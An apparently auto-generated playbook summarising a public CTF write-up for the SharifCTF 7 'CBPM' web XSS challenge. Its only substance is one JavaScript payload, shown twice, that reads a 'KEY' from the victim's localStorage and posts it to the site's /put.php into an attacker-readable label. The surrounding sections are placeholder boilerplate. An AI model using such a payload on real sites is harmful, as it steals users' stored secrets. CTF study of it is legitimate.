# CBPM (web 300)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D8358F7EE477A023`
> Repository: p4-team/ctf
> Original path: 2016-12-16-sharifctf7/web_300_cbpm/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_300_cbpm/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2016 12 16 Sharifctf 7
**Difficulty:** 

## Description

Public 2016 12 16 sharifctf 7 write-up for CBPM (web 300).

## Concept

Public 2016 12 16 sharifctf 7 write-up for CBPM (web 300).

## Objective

Reproduce the documented solution for CBPM (web 300) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

var xmlhttp = new XMLHttpRequest();
xmlhttp.open("POST", "/put.php");
xmlhttp.setRequestHeader("Content-Type", "application/json");
xmlhttp.send(JSON.stringify({"id":"eyJ0ZWFtaWQiOiI3NTUifS4xY0lSS1QuQ0dsWklub3B6ajg4T0k2VjVObVQwLVQ0aVg4","prelabel":"","newlabel":localStorage.getItem('KEY'),"encpass":"1e4f3be4abf38a8b6650312361d2c9cc","iv":"e8831d7a2e67c5aa0012c6af3c064a2d"}));

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

var xmlhttp = new XMLHttpRequest();
xmlhttp.open("POST", "/put.php");
xmlhttp.setRequestHeader("Content-Type", "application/json");
xmlhttp.send(JSON.stringify({"id":"eyJ0ZWFtaWQiOiI3NTUifS4xY0lSS1QuQ0dsWklub3B6ajg4T0k2VjVObVQwLVQ0aVg4","prelabel":"","newlabel":localStorage.getItem('KEY'),"encpass":"1e4f3be4abf38a8b6650312361d2c9cc","iv":"e8831d7a2e67c5aa0012c6af3c064a2d"}));

## Source

- Repository: `p4-team/ctf`
- Path: `2016-12-16-sharifctf7/web_300_cbpm/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_300_cbpm/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
